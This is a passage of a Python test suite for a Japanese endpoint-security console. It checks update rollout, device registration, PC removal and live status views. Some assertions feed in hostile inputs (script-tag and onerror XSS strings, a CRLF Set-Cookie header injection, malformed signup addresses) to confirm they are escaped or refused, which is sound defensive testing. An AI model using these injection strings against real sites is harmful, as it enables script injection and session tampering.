    check("rules_version" not in beat(rules="2026.12.27.3") and beat(rules="2026.12.27.3")["rules_current"] == "1", "...and with it has the newest")
    check("rules_version" not in beat(AUTH_B) and agent.get("/api/v1/update/rules?version=2026.12.27.3", headers=AUTH_B).status_code == 404,
          "a PC it is not rolled out to is not offered it")
    j = beat(AUTH_B, rules="2026.12.27.2")
    check(j["rules_version"] == "2026.12.27.3" and j["rules_current"] == "0"
          and agent.get("/api/v1/update/rules?version=2026.12.27.3", headers=AUTH_B).content == more_rules,
          "...but one installed with those very rules gets the rest of them at once")
    post(A, "/settings/update", "/settings", auto="0")
    check("rules_version" not in beat() and beat(rules="2026.12.27.2")["rules_version"] == "2026.12.27.3",
          "also where updates are switched off: nothing newer, but the rest of what it has")
    post(A, "/settings/update", "/settings", auto="1")
    rollout_tool.main(["--dir", str(inst_dir), "rules", "stop"])
    check("rules_version" not in beat(rules="2026.12.27.2"), "'stop' stops that too")
    # a date with zeros in it: the PC compares the version with the one in the rules file letter by letter
    for end, body in ((".dll", new_rules), ("-registered.dll", more_rules)):
        (inst_dir / f"sheepdog-rules-2027.01.01.2{end}").write_bytes(body)
    rollout_tool.main(["--dir", str(inst_dir), "rules", "2027.01.01.2", "first"])
    check(beat()["rules_version"] == "2027.01.01.3" and beat(AUTH_B, rules="2027.01.01.2")["rules_version"] == "2027.01.01.3"
          and agent.get("/api/v1/update/rules?version=2027.01.01.3", headers=AUTH).content == more_rules
          and "rules_version" not in beat(rules="2027.01.01.3"), "the version is written as the rules write it: 2027.01.01.3, not 2027.1.1.3")
    rollout_tool.main(["--dir", str(inst_dir), "rules", "stop"])
    for end in (".dll", "-registered.dll"):
        (inst_dir / f"sheepdog-rules-2027.01.01.2{end}").unlink()

    # a PC used without registering: told of updates by the number it made for itself, and nothing else
    from app.models import LocalPc
    LK = {"Authorization": "Bearer local-" + "ab" * 32}

    def ask(auth=LK, **over):
        return agent.post("/api/v1/updates", headers=auth, json={"version": "1.0.2", "rules": "2026.12.26.1", **over})

    check(agent.get("/api/v1/update/installer?version=1.0.3", headers=LK).status_code == 401, "a number nobody has heard of fetches nothing")
    r = ask()
    check(r.status_code == 200 and r.json()["upd_version"] == "1.0.3" and r.json()["updates"] == "1"
          and not {"contact_name", "open_important", "share", "commands", "rules_current"} & set(r.json()),
          f"it asks, and is offered the installer as others are; nothing of a console comes with it: {sorted(r.json())}")
    check(agent.get("/api/v1/update/installer?version=1.0.3", headers=LK).content == new_exe, "...and fetches it")
    ask(version="1.0.3")
    with SessionLocal() as s:
        rows = s.query(LocalPc).all()
        check(len(rows) == 1 and rows[0].key_hash == hashlib.sha256(LK["Authorization"][7:].encode()).hexdigest() and rows[0].version == "1.0.3"
              and {c.name for c in LocalPc.__table__.columns} == {"id", "key_hash", "version", "rules_version", "first_seen", "last_seen"},
              "one row, under the hash of the number: no name, no address, no organization")
        agents = s.query(Agent).count()
    for bad in ("Bearer local-" + "ab" * 31, "Bearer local-" + "AB" * 32, "Bearer nope", "", AUTH["Authorization"]):
        check(ask({"Authorization": bad} if bad else {}).status_code == 401, f"not such a number: {bad[:20]}")
    check([agent.post(u, headers=LK, json=j).status_code for u, j in (("/api/v1/heartbeat", HB), ("/api/v1/alerts", {"alerts": []}), ("/api/v1/dealt", {}))] == [401] * 3
          and agent.get("/api/v1/commands/pending", headers=LK).status_code == 401, "the number opens nothing else: what a PC found cannot be sent with it")
    with SessionLocal() as s:
        check(s.query(Agent).count() == agents, "it is a PC of no organization")
    # the newest rules?
    rollout_tool.main(["--dir", str(inst_dir), "rules", "2026.12.27.1", "first"])
    check(ask().json().get("rules_current") == "1" and "rules_version" not in ask().json() and beat().get("rules_current") == "0"
          and beat(AUTH_B).get("rules_current") == "1", "rules still being tried on the first PCs do not make the others' old")
    rollout_tool.main(["--dir", str(inst_dir), "rules", "2026.12.27.1", "all"])
    check(ask().json()["rules_current"] == "0" and ask().json()["rules_version"] == "2026.12.27.1"
          and ask(rules="2026.12.27.1").json()["rules_current"] == "1" and beat(rules="2026.12.27.1")["rules_current"] == "1"
          and "rules_current" not in ask(rules="").json(), "for everybody: older ones are not the newest, that issue is")
    rollout_tool.main(["--dir", str(inst_dir), "rules", "2026.12.27.2", "all"])
    j = ask().json()
    check(j["rules_version"] == "2026.12.27.2" and j["rules_sha256"] == hashlib.sha256(new_rules).hexdigest()
          and agent.get("/api/v1/update/rules?version=2026.12.27.2", headers=LK).content == new_rules,
          "one used without registering is offered the rules anybody may have")
    check([ask(rules=v).json()["rules_current"] for v in ("2026.12.27.2", "2026.12.27.3")] == ["1", "1"]
          and not any("rules_version" in ask(rules=v).json() for v in ("2026.12.27.2", "2026.12.27.3"))
          and agent.get("/api/v1/update/rules?version=2026.12.27.3", headers=LK).status_code == 404,
          "...and never the set for registered PCs, nor can it fetch that")
    rollout_tool.main(["--dir", str(inst_dir), "rules", "stop"])
    check("rules_current" not in beat() and "rules_current" not in ask().json(), "nothing rolled out: nobody can say")
    # forgotten after half a year, when another one comes
    with SessionLocal() as s:
        s.query(LocalPc).update({"last_seen": dt.datetime(2020, 1, 1)})
        s.commit()
    ask({"Authorization": "Bearer local-" + "cd" * 32})
    with SessionLocal() as s:
        check([x.key_hash[:6] for x in s.query(LocalPc)] == [hashlib.sha256(("local-" + "cd" * 32).encode()).hexdigest()[:6]], "one not heard of for half a year is forgotten")
    ratelimit._buckets.clear()
    check([ask({"Authorization": "Bearer local-" + f"{i:064x}"}).status_code for i in range(31)] == [200] * 30 + [429], "new numbers from one address: 30 an hour")
    ratelimit._buckets.clear()

    # a rollout.json somebody edited by hand
    for bad in ('{"installer": {"version": "1.0.3", "to": "everyone"}}', '{"installer": "1.0.3"}', '[1]', '{broken',
                '{"installer": {"version": "1.0.9", "to": "all"}}', '{"installer": {"version": "../x", "to": "all"}}'):
        (inst_dir / "rollout.json").write_text(bad, encoding="utf-8")
        os.utime(inst_dir / "rollout.json", ns=(next(_tick) * 10**9, next(_tick) * 10**9))
        check(set(beat()) - {"gate"} == BASE, f"a roll-out file that cannot be read exactly offers nothing: {bad[:40]}")
    (inst_dir / "rollout.json").unlink()
    (inst_dir / "sheepdog-setup-1.0.5.exe").write_bytes(b"<html>saved the wrong thing</html>")
    check(rollout_tool.main(["--dir", str(inst_dir), "installer", "1.0.5", "all"]) == 1 and set(beat()) - {"gate"} == BASE,
          "a file that is not what its name says is not rolled out")

    # what the PC says about its last attempt
    check(rollout_tool.main(["--dir", str(inst_dir), "installer", "1.0.3", "all"]) == 0, "(rolled out again)")
    beat(update="publisher")
    html = pc_text(A)
    check("新しい版に入れ替わっていません" in html and "発行元のものだと確かめられなかった" in html and "見守りは続いています" in html
          and not [w for w in JARGON if w in visible(html)], "a PC that refused a file says so on its page, in plain words")
    beat(update="install")
    check("入れ替えが終わりませんでした" in pc_text(A), "one whose installer did not finish says that")
    beat(update="<script>alert(1)</script>")
    with SessionLocal() as s:
        check(s.get(Agent, agent_ui_id).update_note == "" and "新しい版に入れ替わっていません" not in pc_text(A),
              "a word the server does not know is not stored")
    beat(update="download"); beat(update="")
    with SessionLocal() as s:
        a_pc = s.get(Agent, agent_ui_id)
        check(a_pc.update_note == "" and a_pc.update_note_at is None, "the note goes when the PC reports no problem")
    check(agent.post("/api/v1/heartbeat", headers=AUTH, json={"version": "1.0.1"}).json().get("upd_version") == "1.0.3",
          "an agent from before this (no 'rules', no 'update' in its heartbeat) is answered as before, plus the offer it ignores")
    html = pc_text(A)
    check("検出の定義データの版" in html and "新しい版を、ほかのパソコンより先に受け取る" in html, "the PC's page shows the rules version and the 'go first' mark")
finally:
    settings.installer_dir = ""
    shutil.rmtree(inst_dir, ignore_errors=True)
check(set(beat()) - {"gate"} == BASE, "with no installer folder nothing is offered")

# --- what the review of the inputs found ---
r = anon.get("/setup/x%3Fy%0d%0aSet-Cookie:a/installer", follow_redirects=False)
r2 = anon.get("/setup/NOSUCHTOKEN12345/installer", follow_redirects=False)
check(r.status_code == 404 and "location" not in r.headers and r2.status_code == 303 and r2.headers["location"] == "/setup/NOSUCHTOKEN12345",
      "only what a token can be made of is put into a redirect")
r = A.get("/pcs")
csp = r.headers["content-security-policy"]
check(all(w in csp for w in ("form-action 'self'", "base-uri 'none'", "frame-ancestors 'none'", "object-src 'none'", "default-src 'self'"))
      and "script-src" not in csp and r.headers["cache-control"] == "no-store" and anon.get("/login").headers["cache-control"] == "no-store",
      "pages say: forms post only here, no frames, no plugins, and nothing is kept by the browser")
check("no-store" not in anon.get("/static/app.css").headers.get("cache-control", ""), "...the style sheet may still be kept")
S2 = TestClient(app)
for bad in ("x@evil.test,y@evil.test", 'x"@evil.test', "x@evil.test\u200b", "<x@evil.test>"):
    t = csrf(S2, "/signup")
    r = S2.post("/signup", data={"org": "Bad", "email": bad, "password": "long-enough-pw-1", "csrf": t}, follow_redirects=False)
    assert r.status_code == 303 and r.headers["location"] == "/signup", (bad, r.headers.get("location"))
with SessionLocal() as s:
    check(s.query(Tenant).filter(Tenant.name == "Bad").count() == 0, "an address that is not one address does not sign up")
big = alert("big_fields", "t", "low", CommandLine="あ" * 70000, Image="C:\\x.exe", Other="y" * 9000)
ingest(key, big)
with SessionLocal() as s:
    fj = s.query(Alert).filter(Alert.rule_id == "big_fields").one().fields_json
    got = _json.loads(fj)
    check(len(fj) <= 65000 and got["Image"] == "C:\\x.exe" and got["Truncated"] == "true" and got["CommandLine"].startswith("あああ")
          and len(got["CommandLine"]) >= 2000, "fields too long for the column are shortened and stay JSON (they were cut in the middle)")
r = agent.post("/api/v1/alerts", headers=AUTH, json={"alerts": [{**alert("bad_event", "t", "low"), "event_id": 2 ** 40}]})
check(r.status_code == 422, "an event number no database column holds is refused")
with SessionLocal() as s:
    c_id = s.add(Command(tenant_id=a_tid, agent_id=agent_ui_id, kind="kill", args="4321", created_by=1)) or s.flush() or s.query(Command).order_by(Command.id.desc()).first().id
    s.commit()
agent.get("/api/v1/commands/pending", headers=AUTH)
r = agent.patch(f"/api/v1/commands/{c_id}", headers=AUTH, json={"state": "<b>done</b>", "result": "x"})
with SessionLocal() as s:
    check(r.status_code == 200 and s.get(Command, c_id).state == "failed", "a command's result is 'done' or 'failed', nothing else")

# --- one PC is one line: the same machine registering again keeps its row; a copy is a PC of its own ---
from app import devices  # noqa: E402
ratelimit._buckets.clear()
HW1, HW2, HW3, OS1, OS2 = "a1" * 16, "b2" * 16, "c3" * 16, "d4" * 16, "e5" * 16


def enroll(code, **body):
    r = TestClient(app).post("/api/v1/enroll", json={"token": code, "os": "Windows", "version": "1.0.2.5", **body})
    assert r.status_code == 200, r.text
    return r.json()["agent_id"], {"Authorization": f"Bearer {r.json()['agent_key']}"}


def pc_count(client):
    return int(re.search(r"data-pccount>(\d+) 台<", client.get("/").text).group(1))


code_a = make_token(A)
n0 = pc_count(A)
id1, auth1 = enroll(code_a, hostname="WIN-DUP", user="sato", hw=HW1, os_id=OS1)
check(pc_count(A) == n0 + 1, "a machine never seen before is a new line")
post(A, f"/pcs/{id1}/name", f"/pcs/{id1}", display_name="佐藤 (受付)")
with SessionLocal() as s:
    s.add(Alert(tenant_id=a_tid, agent_id=id1, rule_id="dup_probe", title="t", level="high", ts="2026-07-06T06:00:00.900Z"))
    s.commit()
id1b, auth1b = enroll(code_a, hostname="WIN-DUP-NEW", user="someone", hw=HW1, os_id=OS2)
check(id1b == id1 and pc_count(A) == n0 + 1, "the same machine registering again (sheepdog or Windows installed again) keeps its line")
with SessionLocal() as s:
    a1 = s.get(Agent, id1)
    check(a1.hostname == "WIN-DUP-NEW" and a1.display_name == "佐藤 (受付)" and a1.os_id == OS2 and a1.hw_id == HW1
          and s.query(Alert).filter(Alert.agent_id == id1, Alert.rule_id == "dup_probe").count() == 1,
          "...with its name and its history; the computer's name and the Windows number are the new ones")
check(agent.post("/api/v1/heartbeat", headers=auth1, json=HB).status_code == 401
      and agent.post("/api/v1/heartbeat", headers=auth1b, json={**HB, "hw": HW1, "os_id": OS2}).status_code == 200,
      "the key from before no longer works, the new one does")
id2, auth2 = enroll(code_a, hostname="WIN-DUP-NEW", user="sato", hw=HW2, os_id=OS2)
check(id2 != id1 and pc_count(A) == n0 + 2, "a copy of a virtual machine (another board, the same Windows) is a PC of its own")
idB, authB2 = enroll(tokenB, hostname="WIN-DUP-NEW", hw=HW1, os_id=OS2)
with SessionLocal() as s:
    check(idB != id1 and s.get(Agent, idB).tenant_id != a_tid and s.get(Agent, id1).tenant_id == a_tid
          and agent.post("/api/v1/heartbeat", headers=auth1b, json=HB).status_code == 200,
          "the same machine registering with another organization's code does not touch this organization's line")
# no number from the board: the Windows number stands in
id3, auth3 = enroll(code_a, hostname="WIN-NOHW", hw="", os_id=OS1)
id3b, auth3b = enroll(code_a, hostname="WIN-NOHW", hw="0" * 31, os_id=OS1)
id3c, _ = enroll(code_a, hostname="WIN-NOHW", os_id="e" * 32)
check(id3b == id3 and id3c != id3, "a machine whose board has no number is told apart by its Windows number")
id4, _ = enroll(code_a, hostname="WIN-OLD")
id4b, _ = enroll(code_a, hostname="WIN-OLD")
check(id4b != id4, "an agent that says neither (an older version) is a new line each time, as before")
check(devices.clean("A1" * 16) == HW1 and devices.clean("zz" * 16) == "" and devices.clean("a1" * 8) == ""
      and devices.clean("<script>") == "" and devices.clean("a1" * 33) == "", "an id is lower-case hex of the agent's length, or nothing")

# a PC registered by an older version learns which machine it is from its heartbeat
agent.post("/api/v1/heartbeat", headers=AUTH, json={**HB, "hw": HW3, "os_id": OS1})
with SessionLocal() as s:
    check(s.get(Agent, agent_ui_id).hw_id == HW3 and s.get(Agent, agent_ui_id).dup_at is None, "a PC from before learns its number from the heartbeat")
check("同じ登録が" not in pc_text(A), "one machine with one key: nothing is said")
# a copy made after registering: two machines, one key
agent.post("/api/v1/heartbeat", headers=AUTH, json={**HB, "hw": HW2, "os_id": OS1})
page = pc_text(A)
check("同じ登録が、別のパソコンでも使われています" in visible(page) and "別のパソコンでも使われています" in pc_line(A),
      "a heartbeat with this PC's key from another machine is said on its page and on the list")
with SessionLocal() as s:
    check(s.get(Agent, agent_ui_id).hw_id == HW3 and s.get(Agent, agent_ui_id).dup_hw == HW2, "...and the PC stays the one that was registered")
db_set(Agent, (Agent.id == agent_ui_id,), dup_at=utcnow() - dt.timedelta(hours=25))
check("同じ登録が" not in pc_text(A), "a day after the other machine was last heard from, it is no longer said")
# the board was replaced: the old one is gone, the new one keeps reporting
db_set(Agent, (Agent.id == agent_ui_id,), hw_seen_at=utcnow() - dt.timedelta(days=8))
agent.post("/api/v1/heartbeat", headers=AUTH, json={**HB, "hw": HW2, "os_id": OS1})
with SessionLocal() as s:
    a_pc = s.get(Agent, agent_ui_id)
    check(a_pc.hw_id == HW2 and a_pc.dup_hw == "" and a_pc.dup_at is None, "a new board that is the only one heard from for a week becomes this PC's")
check("同じ登録が" not in pc_text(A), "...without a warning")
db_set(Agent, (Agent.id == agent_ui_id,), hw_id=HW3, hw_seen_at=utcnow(), dup_hw="", dup_at=None)
agent.post("/api/v1/heartbeat", headers=AUTH, json=HB)
with SessionLocal() as s:
    check(s.get(Agent, agent_ui_id).hw_id == HW3, "a heartbeat that says nothing changes nothing")

# the mark "go first" is on the page itself, not in a fold
check('action="/pcs/%d/update-first"' % agent_ui_id in visible(pc_text(A)), "the 'takes a new version first' mark is not hidden in a fold")

# two lines with one name: said on the one that has been silent longer
db_set(Agent, (Agent.id == id4,), last_seen=utcnow() - dt.timedelta(days=3))
check("同じ名前のパソコンが、もう 1 台あります" in A.get(f"/pcs/{id4}").text and "同じ名前のパソコンが" not in A.get(f"/pcs/{id4b}").text,
      "two lines with one computer name: the older one says so")
check("同じ名前のパソコンが" not in A.get(f"/pcs/{id2}").text and "同じ名前のパソコンが" not in A.get(f"/pcs/{id1}").text,
      "...but not two that are known to be different machines")

# the list: 「追加する」 is a button to a page of its own, and 「削除」 is on the PC's page
lst = A.get("/").text
check('href="/pcs/add"' in lst and "案内を作る" not in lst and "登録コードを発行する" not in lst and 'id="add"' not in lst,
      "the list no longer carries the steps for adding a PC: a button at the top leads to their page")
check(f'href="/pcs/{id4}/remove"' in A.get(f"/pcs/{id4}").text and "/remove" not in lst
      and "/remove" not in pc_text(V, f"/pcs/{id4}") and 'href="/pcs/add"' in V.get("/").text,
      "an administrator has 削除 at the top of a PC's page; a viewer has not")
check("data-pclist" in lst and '<nav class="rows"' in lst and '<nav class="rows"' in alist(A.get("/alerts").text)
      and '<main class="fill">' in A.get("/alerts?show=quiet").text and '<main class="fill">' not in settings_all(A), "the list of PCs scrolls by itself, and the pages of lists scroll their list, not the page")
r = A.get(f"/pcs/{id4}/remove")
check(r.status_code == 200 and "一覧から削除しますか" in r.text and f'action="/pcs/{id4}/remove"' in r.text
      and 'name="sure" value="1"' in r.text and not [w for w in JARGON if w in visible(r.text)],
      "削除 leads to a page that says which PC and what follows, and asks")
with SessionLocal() as s:
    check(V.get(f"/pcs/{id4}/remove", follow_redirects=False).status_code == 303
          and B.get(f"/pcs/{id4}/remove", follow_redirects=False).status_code == 303
          and "一覧から削除しますか" not in V.get(f"/pcs/{id4}/remove").text and s.get(Agent, id4).removed_at is None,
          "opening that page takes nothing off the list, and a viewer or another organization cannot open it")
A.get("/pcs"), V.get("/pcs"), B.get("/pcs")     # the messages of the refusals above are shown and gone

# taking a PC off the list
r = post(V, f"/pcs/{id4}/remove", f"/pcs/{id4}", sure="1")
r2 = post(B, f"/pcs/{id4}/remove", "/pcs", sure="1")
r3 = A.post(f"/pcs/{id4}/remove", data={"sure": "1", "csrf": "wrong"}, follow_redirects=False)
r4 = post(A, f"/pcs/{id4}/remove", f"/pcs/{id4}")
with SessionLocal() as s:
    check(s.get(Agent, id4).removed_at is None and "/remove" not in pc_text(V, f"/pcs/{id4}") and f'action="/pcs/{id4}/remove"' in A.get(f"/pcs/{id4}/settings").text
          and r4.headers["location"] == f"/pcs/{id4}/settings#remove",
          "a viewer, another organization, a wrong token or a missing tick take nothing off the list")
with SessionLocal() as s:
    s.add(Alert(tenant_id=a_tid, agent_id=id1, rule_id="dup_probe2", title="t", level="high", ts="2026-07-06T06:00:00.901Z"))
    s.add(Command(tenant_id=a_tid, agent_id=id1, kind="kill", args="4321", created_by=1))
    s.commit()
n1 = pc_count(A)
r = post(A, f"/pcs/{id1}/remove", f"/pcs/{id1}", sure="1")
check(r.status_code == 303 and r.headers["location"] == "/pcs" and "一覧から削除しました" in A.get("/pcs").text and pc_count(A) == n1 - 1,
      "an administrator takes a PC off the list")
with SessionLocal() as s:
    check(agent.post("/api/v1/heartbeat", headers=auth1b, json=HB).status_code == 401
          and agent.get("/api/v1/commands/pending", headers=auth1b).status_code == 401, "its key no longer works")
    check(s.query(Alert).filter(Alert.agent_id == id1, Alert.status == "open").count() == 0
          and s.query(Alert).filter(Alert.agent_id == id1).count() == 2
          and s.query(Command).filter(Command.agent_id == id1, Command.state == "pending").count() == 0,
          "its open お知らせ are closed and its pending commands withdrawn; nothing is deleted")
    probe = s.query(Alert).filter(Alert.rule_id == "dup_probe2").one().id
check(A.get(f"/pcs/{id1}", follow_redirects=False).status_code == 303
      and post(A, f"/pcs/{id1}/isolate", "/pcs", state="on").status_code == 303, "its page is gone and it takes no commands")
with SessionLocal() as s:
    check(s.query(Command).filter(Command.agent_id == id1, Command.kind == "isolate").count() == 0, "...none was queued")
page = A.get(f"/alerts/{probe}?show=all").text
check("一覧から外したパソコン" in page and f'href="/pcs/{id1}"' not in page, "an お知らせ of that PC says so instead of linking to a page that is gone")
id1c, auth1c = enroll(code_a, hostname="WIN-DUP-NEW", hw=HW1, os_id=OS2)
check(id1c == id1 and pc_count(A) == n1 and agent.post("/api/v1/heartbeat", headers=auth1c, json=HB).status_code == 200,
      "sheepdog installed again on a PC taken off the list brings its line back")
# a PC that is cut off cannot be taken off the list (nobody could release it then)
post(A, f"/pcs/{id2}/isolate", f"/pcs/{id2}/isolate", state="on")
r = post(A, f"/pcs/{id2}/remove", f"/pcs/{id2}", sure="1")
with SessionLocal() as s:
    check(s.get(Agent, id2).removed_at is None and "先に、切り離しを解除してください" in A.get(f"/pcs/{id2}").text,
          "a PC with an isolation under way is not taken off the list")
r = A.get(f"/pcs/{id2}/remove", follow_redirects=False)
check(r.status_code == 303 and r.headers["location"] == f"/pcs/{id2}" and "先に、切り離しを解除してください" in A.get(f"/pcs/{id2}").text
      and f'href="/pcs/{id2}/remove"' not in A.get(f"/pcs/{id2}").text, "...nor offered 削除 on its page")
post(A, f"/pcs/{id2}/isolate", f"/pcs/{id2}", state="off")
ratelimit._buckets.clear()

# --- what only the PC knows, on the pages of that PC: asked for while a page is open, and only then ---
from app import pcview as pv  # noqa: E402
from app.models import PcView  # noqa: E402
VIEW = f"{PC}/view/live"
def vlive(c, view="home", have=0, token=None):
    return c.post(VIEW, data={"csrf": csrf(c, PC) if token is None else token, "view": view, "have": str(have)})
def pending():
    return agent.get("/api/v1/commands/pending", headers=AUTH).json()
def age_view(kind, seconds):
    with SessionLocal() as s:
        row = s.query(PcView).filter(PcView.agent_id == agent_ui_id, PcView.kind == kind).order_by(PcView.id.desc()).first()
        row.created_at = row.created_at - _dt.timedelta(seconds=seconds)
        cmd = s.get(Command, row.command_id)
        cmd.created_at = cmd.created_at - _dt.timedelta(seconds=seconds)
        s.commit()
with SessionLocal() as s:
    version_before = s.get(Agent, agent_ui_id).version
check(pv.version_of("1.0.2.12") == (1, 0, 2, 12) and pv.version_of("x") == () and pv.version_of("") == ()
      and (1, 0, 2, 11) < pv.MIN_VERSION <= (1, 0, 2, 12), "the first version that can say these things is 1.0.2.12")
db_set(Agent, (Agent.id == agent_ui_id,), version="1.0.2.11")
pages = {part: A.get(PC + part).text for part in ("", "/log", "/log?f=fp", "/log?f=sus", "/log?f=kil", "/hist", "/net", "/guard", "/about")}
check(all(f'data-live="{VIEW}"' in pages[part] and "1.0.2.12 からのパソコンで見られます" in pages[part] for part in ("", "/log", "/net", "/guard", "/about"))
      and "data-live" not in pages["/hist"] and "data-live" not in pages["/log?f=sus"],
      "an older sheepdog: the pages say which version shows this")
check(not [w for w in JARGON if any(w in visible(h) for h in pages.values())], "the pages of a PC use no jargon")
r = vlive(A)
check(r.status_code == 200 and r.json()["state"] == "old" and "html" not in r.json() and pending() == [], "...and the PC is not asked for what it cannot say")
db_set(Agent, (Agent.id == agent_ui_id,), version="1.0.2.12")
check("からのパソコンで見られます" not in A.get(PC).text and pending() == [], "a new enough sheepdog: opening the page alone asks nothing")
check(vlive(A, token="nope").status_code == 403 and vlive(A, view="nonsense").status_code == 404
      and B.post(VIEW, data={"csrf": csrf(B, "/"), "view": "home"}).status_code == 404 and pending() == [],
      "view: not without the page's token, not an unknown part, not another organization's PC")
check(vlive(V).json()["state"] == "view" and pending() == [], "somebody who only looks does not make the PC send anything")
r = vlive(A)
cmds = pending()
check(r.json()["state"] == "asking" and len(cmds) == 1 and cmds[0]["kind"] == "view" and cmds[0]["args"] == "state", "an administrator's open page asks the PC")
check(vlive(A, view="log").json()["state"] == "asking" and vlive(A, view="guard").json()["state"] == "asking" and pending() == [],
      "one question at a time, whichever part is open: they all read the same answer")
cid = cmds[0]["id"]
STATE = {"now": NOW_S, "v": "1.0.2.12", "kind": "ok", "sensor": "kernel", "rules_ver": "2026.12.27.1", "drv_ver": "1.1.0.0", "drv_dropped": 0,
         "check_at": NOW_S - 30, "check_bad": 0, "server_ok": NOW_S - 5, "limits": {"feed": 100, "recent": 100, "check_stale": 300},
         "host": "<b>WIN-A</b>", "contact": {"name": "x", "phone": "y"}, "notice": {"text": "z"},
         "posture": {"at": NOW_S - 600, "av": 1, "fw": 0, "wu_days": 41, "enc": 0,
                     "on": {"av": 0, "fw": 1, "wu": 1, "reboot": 0, "enc": 1, "rdp": 1, "smb1": 0, "uac": 0, "autologon": 0, "wdigest": 0}},
         "stopped": [{"t": NOW_S - 7200, "act": 1, "id": "ransom_shadow_delete", "ja": "バックアップを消そうとしました", "title": "Shadow copy deletion",
                      "image": "C:\\Windows\\System32\\vssadmin.exe"},
                     {"t": NOW_S - 9000, "act": 2, "id": "x", "ja": "", "title": "<script>alert(1)</script>", "image": "C:\\Temp\\<i>evil</i>.exe"},
                     {"t": NOW_S - 9500, "act": 1, "id": "user_stop", "ja": "本人が止めた", "title": "", "image": "C:\\Users\\suzuki\\own-choice.exe"}],
         "live": {"seen": 48211, "rules": 57, "started_at": NOW_S - 20000, "last_at": NOW_S - 2, "g": [1200, 310, 2204, 9100, 880, 34000, 517],
                  "m": list(range(60)),
                  "f": [{"t": NOW_S - 3, "g": 0, "h": 0, "n": 7, "who": "chrome.exe", "what": "explorer.exe"},
                        {"t": NOW_S - 4, "g": 5, "h": 0, "n": 1, "who": "Zoom.exe", "what": ""},
                        {"t": NOW_S - 6, "g": 3, "h": 1, "n": 1, "who": "<img src=x onerror=alert(1)>", "what": ""}]}}
check(agent.post(f"/api/v1/commands/{cid}/data", headers=AUTH, json={"events": []}).status_code == 422
      and agent.post(f"/api/v1/commands/{cid}/data", headers=AUTH_B, json={"events": [STATE]}).status_code == 404,
      "an answer that is not one, or from another organization's PC, is not taken")
r = agent.post(f"/api/v1/commands/{cid}/data", headers=AUTH, json={"scanned": 1, "matched": 1, "events": [STATE]})
check(r.status_code == 200 and r.json() == {"ok": True, "stored": 1}
      and agent.post(f"/api/v1/commands/{cid}/data", headers=AUTH, json={"events": [STATE]}).status_code == 409, "the PC's answer is stored, once")
agent.patch(f"/api/v1/commands/{cid}", headers=AUTH, json={"state": "done", "result": "view: sent state"})
with SessionLocal() as s:
    kept = s.query(PcView).filter(PcView.agent_id == agent_ui_id, PcView.kind == "state").one().data
check("contact" not in kept and "notice" not in kept and "WIN-A" not in kept and '"phone"' not in kept and "own-choice" not in kept and "user_stop" not in kept,
      "only what the pages show is kept of it, and never what the person at the PC stopped for themselves")
PREVIEW = pathlib.Path(__file__).resolve().parents[2] / "build" / "preview" / "agent"
if (PREVIEW / "view-state.json").exists() and (PREVIEW / "view-net.json").exists():
    # what the agent itself writes (tests\agent\localui_test.c, run with a folder for its previews): the console reads all of it
    import json as _json  # noqa: E402
    raw = _json.loads((PREVIEW / "view-state.json").read_text(encoding="utf-8"))
    got = pv.clean_state([raw])
    seen = pv.live(got)
    check(got["v"] == raw["v"] and got["drv_ver"] == raw["drv_ver"] and got["rules_ver"] == raw["rules_ver"] and len(got["stopped"]) == len(raw["stopped"])
          and seen and len(seen["feed"]) == len(raw["live"]["f"]) and pv.guard(got, utcnow())["win"] and pv.health(got, utcnow()),
          "the answer the agent's own code writes is read whole by the console (the two are in step)")
    raw = _json.loads((PREVIEW / "view-net.json").read_text(encoding="utf-8"))
    got = pv.clean_net([raw])
    check(len(got["devs"]) == len(raw["devs"]) and got["gw"] == raw["gw"] and pv.net(got, utcnow())["here"], "...and so is its list of devices")
else:
    print("  skip: no preview of the agent's own answer (run localui_test with a folder for its previews)")
j = vlive(A).json()
check(j["state"] == "live" and j["id"] and "48,211" in j["html"] and "アプリの起動" in j["html"] and "1,200" in j["html"] and j["at"] > 0
      and pending() == [], "the page gets it as a piece: what the PC is checking, in numbers; a fresh answer is not asked for again")
check("html" not in vlive(A, have=j["id"]).json(), "...and not a second time to a page that has it")
h = vlive(A, view="log").json()["html"]
check("chrome.exe が起動しました (explorer.exe から) ×7" in h and "Zoom.exe が通信しました" in h and "記録しました" in h
      and "<img src=x" not in h and "&lt;img src=x onerror=alert(1)&gt;" in h, "the log: the PC's lines in the words of its own page, and a name is only ever text")
h = vlive(A, view="log-fp").json()["html"]
check("chrome.exe" in h and "Zoom.exe" not in h, "アプリの起動: only those lines")
h = vlive(A, view="log-kil").json()["html"]
check("バックアップを消そうとしました" in h and "vssadmin.exe" in h and "止めました" in h and "<script>alert(1)" not in h and "<i>evil" not in h,
      "止めたアプリ: what sheepdog ended by itself there")
h = vlive(A, view="guard").json()["html"]
check("ウイルス対策" in h and "ファイアウォール" in h and "41 日" in h and "リモート デスクトップ" in h and "<form" not in h,
      "パソコンの守り: what Windows does to protect the PC, and the settings that invite an attack")
h = vlive(A, view="about").json()["html"]
check("1.1.0.0" in h and "異常はありません" in h, "くわしい情報: how the PC's own watching is doing")
page = A.get(PC + "/guard").text
check("ウイルス対策" in page and f'href="{PC}/autoruns"' in page and f'data-id="{j["id"]}"' in page, "the page itself shows the newest answer when it is opened")
check("48,211" in V.get(PC).text and vlive(V).json()["state"] == "view" and pending() == [], "somebody who only looks sees what an administrator's page fetched")
age_view("state", 15)
vlive(A, have=j["id"])
cmds = pending()
check(len(cmds) == 1 and cmds[0]["args"] == "state", "after 15 seconds an open page asks again")
agent.patch(f"/api/v1/commands/{cmds[0]['id']}", headers=AUTH, json={"state": "failed", "result": "unknown kind"})
j2 = vlive(A, have=j["id"]).json()
check(j2["state"] == "failed" and "用意できませんでした" in j2["note"] and pending() == [], "a PC that could not: said, and not asked again at once")
age_view("state", 301)
vlive(A, have=j["id"])
with SessionLocal() as s:
    asked_again = s.query(Command).filter(Command.agent_id == agent_ui_id, Command.kind == "view").order_by(Command.id.desc()).first()
    check(asked_again.state == "pending" and asked_again.args == "state", "...but five minutes later it is")
    asked_again = asked_again.id
age_view("state", 601)
with SessionLocal() as s:
    check(pending() == [] and s.get(Command, asked_again).state == "canceled",
          "a question nobody fetched for ten minutes is not handed to the PC: with no page open, nothing is sent")
    check(s.query(PcView).filter(PcView.agent_id == agent_ui_id).count() <= 3
          and s.query(Command).filter(Command.agent_id == agent_ui_id, Command.kind == "view").count() <= 3, "the questions that are over do not pile up")
# the devices on the PC's network
r = vlive(A, view="net")
cmds = pending()
